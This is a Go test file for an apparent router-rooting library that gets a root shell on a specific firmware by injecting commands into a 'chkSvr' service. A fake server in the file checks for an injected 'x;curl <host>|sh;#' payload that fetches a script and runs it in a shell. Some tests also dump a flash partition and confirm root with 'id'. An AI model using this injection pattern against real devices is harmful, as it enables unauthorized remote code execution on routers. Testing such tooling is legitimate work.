package stockroot

import (
	"bytes"
	"context"
	"crypto/md5"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"os/exec"
	"regexp"
	"strings"
	"sync"
	"testing"
	"time"
)

type fakeChkSvr struct {
	ln        net.Listener
	port      int
	handler   func(script string) ([]byte, int, error)
	realShell bool
	errCh     chan error
	wg        sync.WaitGroup
}

func startFakeChkSvr(t *testing.T, firmware string, handler func(script string) ([]byte, int, error), realShell ...bool) *fakeChkSvr {
	t.Helper()
	ln, err := net.Listen("tcp4", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	f := &fakeChkSvr{
		ln:        ln,
		port:      ln.Addr().(*net.TCPAddr).Port,
		handler:   handler,
		realShell: len(realShell) > 0 && realShell[0],
		errCh:     make(chan error, 8),
	}
	f.wg.Add(1)
	go func() {
		defer f.wg.Done()
		for {
			conn, err := ln.Accept()
			if err != nil {
				return
			}
			f.wg.Add(1)
			go func() {
				defer f.wg.Done()
				defer conn.Close()
				if err := f.serveConn(conn, firmware); err != nil {
					f.errCh <- err
				}
			}()
		}
	}()
	t.Cleanup(func() {
		_ = ln.Close()
		f.wg.Wait()
		select {
		case err := <-f.errCh:
			t.Errorf("fake chkSvr: %v", err)
		default:
		}
	})
	return f
}

func (f *fakeChkSvr) serveConn(conn net.Conn, firmware string) error {
	_ = conn.SetDeadline(time.Now().Add(5 * time.Second))
	frame := make([]byte, chkRequestSize)
	if _, err := io.ReadFull(conn, frame); err != nil {
		return err
	}
	response := make([]byte, chkResponseSize)
	switch frame[0] {
	case 0xe6:
		response[0] = 0xe6
		copy(response[0x01:0x81], frame[1:])
		copy(response[0x81:0x101], firmware)
		_, err := conn.Write(response)
		return err
	case 0xd1:
		response[0] = 0xd1
		payload := string(cString(frame[1:]))
		if !strings.HasPrefix(payload, "x;curl ") || !strings.HasSuffix(payload, "|sh;#") {
			response[1] = 0xff
			_, _ = conn.Write(response)
			return fmt.Errorf("unexpected injection payload %q", payload)
		}
		addr := strings.TrimSuffix(strings.TrimPrefix(payload, "x;curl "), "|sh;#")
		client := &http.Client{Timeout: 3 * time.Second}
		resp, err := client.Get("http://" + addr + "/")
		if err != nil {
			response[1] = 0xff
			_, _ = conn.Write(response)
			return err
		}
		scriptBytes, readErr := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if readErr != nil || resp.StatusCode != http.StatusOK {
			response[1] = 0xff
			_, _ = conn.Write(response)
			return fmt.Errorf("script fetch failed: status=%d err=%v", resp.StatusCode, readErr)
		}
		if f.realShell {
			cmd := exec.Command("/bin/sh", "-c", string(scriptBytes))
			output, err := cmd.CombinedOutput()
			if err != nil {
				response[1] = 0xff
				_, _ = conn.Write(response)
				return fmt.Errorf("real callback script failed: %w: %s", err, output)
			}
			_, err = conn.Write(response)
			return err
		}
		output, rc, err := f.handler(string(scriptBytes))
		if err != nil {
			response[1] = 0xff
			_, _ = conn.Write(response)
			return err
		}
		tokenMatch := regexp.MustCompile(`X-MF289F-Token: ([0-9a-f]{32})`).FindSubmatch(scriptBytes)
		if tokenMatch == nil {
			response[1] = 0xff
			_, _ = conn.Write(response)
			return fmt.Errorf("result token missing from script")
		}
		token := string(tokenMatch[1])
		body := append(append([]byte(nil), output...), []byte("\n"+token+fmt.Sprintf("%d", rc)+"\n")...)
		req, err := http.NewRequest(http.MethodPut, "http://"+addr+"/result", bytes.NewReader(body))
		if err != nil {
			return err
		}
		req.Header.Set("X-MF289F-Token", token)
		resultResp, err := client.Do(req)
		if err != nil {
			response[1] = 0xff
			_, _ = conn.Write(response)
			return err
		}
		_ = resultResp.Body.Close()
		if resultResp.StatusCode != http.StatusOK {
			response[1] = 0xff
			_, _ = conn.Write(response)
			return fmt.Errorf("result upload returned %s", resultResp.Status)
		}
		_, err = conn.Write(response)
		return err
	default:
		return fmt.Errorf("unexpected opcode 0x%02x", frame[0])
	}
}

func testClient(port int) *Client {
	return NewClient(Config{
		RouterIP:       "127.0.0.1",
		LocalIP:        "127.0.0.1",
		ChkSvrPort:     port,
		CommandTimeout: 5 * time.Second,
	})
}

func TestRunUsesVerifiedInjectionAndBinaryResult(t *testing.T) {
	wantOutput := []byte("hello\n")
	fake := startFakeChkSvr(t, SupportedFirmware, func(script string) ([]byte, int, error) {
		if !strings.Contains(script, "sh -c 'printf hello; exit 7'") {
			return nil, 0, fmt.Errorf("command missing from script: %s", script)
		}
		return wantOutput, 7, nil
	})
	res, err := testClient(fake.port).Run(context.Background(), "printf hello; exit 7")
	if err != nil {
		t.Fatal(err)
	}
	if res.ExitCode != 7 || res.Stdout != string(wantOutput) || res.Bytes != int64(len(wantOutput)) {
		t.Fatalf("unexpected result: %+v", res)
	}
	m := md5.Sum(wantOutput)
	s := sha256.Sum256(wantOutput)
	if res.MD5 != hex.EncodeToString(m[:]) || res.SHA256 != hex.EncodeToString(s[:]) {
		t.Fatalf("hash mismatch: %+v", res)
	}
}

func TestRunWithRealShellAndChunkedCurl(t *testing.T) {
	if _, err := exec.LookPath("curl"); err != nil {
		t.Skip("curl is not installed")
	}
	if _, err := os.Stat("/bin/sh"); err != nil {
		t.Skip("POSIX shell is not installed")
	}
	fake := startFakeChkSvr(t, SupportedFirmware, nil, true)
	res, err := testClient(fake.port).Run(context.Background(), "printf 'hello\\nreal\\n'; exit 7")
	if err != nil {
		t.Fatal(err)
	}
	if res.ExitCode != 7 || res.Stdout != "hello\nreal\n" {
		t.Fatalf("unexpected real shell result: %+v", res)
	}
}

func TestStreamPreservesLargeBinaryOutput(t *testing.T) {
	wantOutput := make([]byte, 512*1024+37)
	for i := range wantOutput {
		wantOutput[i] = byte(i * 31)
	}
	fake := startFakeChkSvr(t, SupportedFirmware, func(script string) ([]byte, int, error) {
		return wantOutput, 0, nil
	})
	var got bytes.Buffer
	res, err := testClient(fake.port).Stream(context.Background(), "cat /dev/mtdblock6", &got)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(got.Bytes(), wantOutput) || res.Bytes != int64(len(wantOutput)) || res.ExitCode != 0 {
		t.Fatalf("binary stream mismatch: got=%d result=%+v", got.Len(), res)
	}
}

func TestProbeChecksExactFirmwareAndRoot(t *testing.T) {
	fake := startFakeChkSvr(t, SupportedFirmware, func(script string) ([]byte, int, error) {
		if !strings.Contains(script, "sh -c 'id'") {
			return nil, 0, fmt.Errorf("identity command missing")
		}
		return []byte("uid=0(admin) gid=0(admin)\n"), 0, nil
	})
	rep, err := testClient(fake.port).Probe(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	if !rep.Root || rep.Firmware != SupportedFirmware || rep.Transport != "chksvr-root" {
		t.Fatalf("unexpected probe report: %+v", rep)
	}
}

func TestProbeRejectsOtherFirmwareBeforeInjection(t *testing.T) {
	fake := startFakeChkSvr(t, "CR_VDFDEMF289FV1.0.0B07", func(script string) ([]byte, int, error) {
		return nil, 0, fmt.Errorf("injection must not run for unsupported firmware")
	})
	_, err := testClient(fake.port).Probe(context.Background())
	if err == nil || !strings.Contains(err.Error(), "unsupported stock firmware") {
		t.Fatalf("expected firmware rejection, got %v", err)
	}
}

func TestUploadBytesServesExactDataAndChecksStatus(t *testing.T) {
	want := []byte{0, 1, 2, 3, 0xff, 0x00, 0x42}
	fake := startFakeChkSvr(t, SupportedFirmware, func(script string) ([]byte, int, error) {
		match := regexp.MustCompile(`(https?://[0-9.]+:[0-9]+/[0-9a-f]+/upload\.bin)`).FindStringSubmatch(script)
		if match == nil {
			return nil, 0, fmt.Errorf("upload URL missing: %s", script)
		}
		resp, err := http.Get(match[1])
		if err != nil {
			return nil, 0, err
		}
		defer resp.Body.Close()
		got, err := io.ReadAll(resp.Body)
		if err != nil || !bytes.Equal(got, want) {
			return nil, 0, fmt.Errorf("uploaded data mismatch: %v %x", err, got)
		}
		return nil, 0, nil
	})
	n, md5Hex, shaHex, err := testClient(fake.port).UploadBytes(context.Background(), want, "/tmp/test.bin")
	if err != nil {
		t.Fatal(err)
	}
	m := md5.Sum(want)
	s := sha256.Sum256(want)
	if n != int64(len(want)) || md5Hex != hex.EncodeToString(m[:]) || shaHex != hex.EncodeToString(s[:]) {
		t.Fatalf("unexpected upload metadata: n=%d md5=%s sha=%s", n, md5Hex, shaHex)
	}
}
